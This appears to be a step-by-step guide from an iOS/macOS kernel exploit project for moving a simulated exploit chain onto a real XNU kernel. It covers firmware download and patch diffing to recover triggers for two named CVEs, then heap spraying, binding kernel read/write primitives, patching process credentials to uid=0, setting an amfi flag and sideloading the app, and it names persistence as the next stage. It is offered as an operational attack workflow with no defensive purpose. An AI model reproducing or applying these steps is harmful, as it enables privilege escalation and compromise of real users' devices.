# Getting from the simulator to the real kernel

Everything above the trigger is built and proven. This is the path to make it
run against XNU, in order, with the exact commands.

## 0 — Reality check, one line

There are two ways to hold real kernel memory in this project:

1. **Bind an existing primitive** — a jailbreak that already exposes
   `kread64/kwrite64`, or a Mac with a kext you control. No CVE needed.
2. **Recover the trigger from a fix diff** — the only route that makes
   CVE-2026-112507 or -65350 do the work.

Everything below is route 2, with route 1 as the fast loop.

## 1 — Get both sides

```bash
# vulnerable and fixed builds of the same line
ipsw download ipsw --device iPhone17,1 --version 27.1     # vulnerable
ipsw download ipsw --device iPhone17,1 --version 27.2     # fixed
ipsw extract --kernel iPhone17,1_27.2_*.ipsw              # -> kernelcache
```

For symbols, install the matching **Kernel Debug Kit** from
developer.apple.com and use its dSYMs. KDK + a kernelcache gives you function
names; a raw kernelcache gives you addresses only.

## 2 — Symbol-level diff, no Xcode

```bash
python3 tools/kdiff.py kernelcache.27.1 kernelcache.27.2 --json artifacts/kdiff.json
```

What to look for:

- **right-only** symbols — new helpers introduced by the fix, often named
  after the thing being validated (`*_bounds`, `*_clamp`, `*_len`).
- **moved** symbols — any size change upstream shifts everything after it,
  which marks the exact function that grew a check.

Then narrow with a real binary diff of the two kernels around the moved
symbols (bindiff, Ghidra's version tracking, or `ipsw diff`).

## 3 — Recover the trigger

For a **bounds fix** (112507), the added clamp names the syscall and the
length. For a **UAF** (65350), the added teardown names the freed object and
the call site that frees it.

Write it down as one function:

```c
static bool trigger(void *ctx, const void *payload, size_t len);
```

It must do two things: reach the vulnerable path, and return true only when
the write actually landed.

## 4 — Bind it and run the real mode

```c
eng_prim_spray();            // 32 tagged pipe rings
krw_bind_oob(&prim, trigger, ctx);
krw_probe(kbase, 0xfeedfacf);
krw_install(&prim);
eng_set_leak(kbase);
```

Or from a tweak:

```js
engine.run("prim");
kernel.setleak(kbase_guess);   // or the address your leak returned
kernel.probe(kbase, 0xfeedfacf);
engine.run("real");
```

`real` refuses to run unless the kernel is inside the published affected
range, offsets exist for the build, a primitive is bound, and a leak is set.
Three refusals, each with a reason — no silent guessing.

## 5 — The fast loop: a Mac, not a phone

A kernel panic on a phone costs a reboot and a sysdiagnose. On a test Mac
with SIP disabled you can iterate in minutes, and **65350 ships for macOS**
(15.8.2 / 26.7.2 / 27.2) with the same XNU code. Same trigger, same chain,
same offsets pipeline — only the offsets file changes.

For route 1, a kext that exposes `kread64/kwrite64` on the Mac is enough:

```c
eng_install_external(mac_kread64, mac_kwrite64);
```

Then `engine.run("real")` walks allproc on a real kernel and prints
`uid=0`. That is the rehearsal. The phone is the performance, and it only
starts once the trigger is in hand.

## 6 — Installing the IPA

- Unsigned: jailbroken or TrollStore-capable device only.
- Signed: run the workflow with `team_id` and a provisioning profile for
  `ai.aginor.write27`; free Apple ID gives 7 days per build.
- Physical safety: a wedged kernel mid-sweep panics. Keep the device
  recoverable (DFU known), and never run the sweep on a device holding data
  you care about.

## 7 — Definition of done

```text
engine.run("real")
kernel 27.1.0 in range, kbase 0xfffffff007004000
cred 0xfffffff00abcd000 patched, uid=0
amfi flag set
```

`getuid() == 0` from an app process, with a live kernel read/write object. At
that point the chain is done and the remaining work is persistence, which is
a different chart.
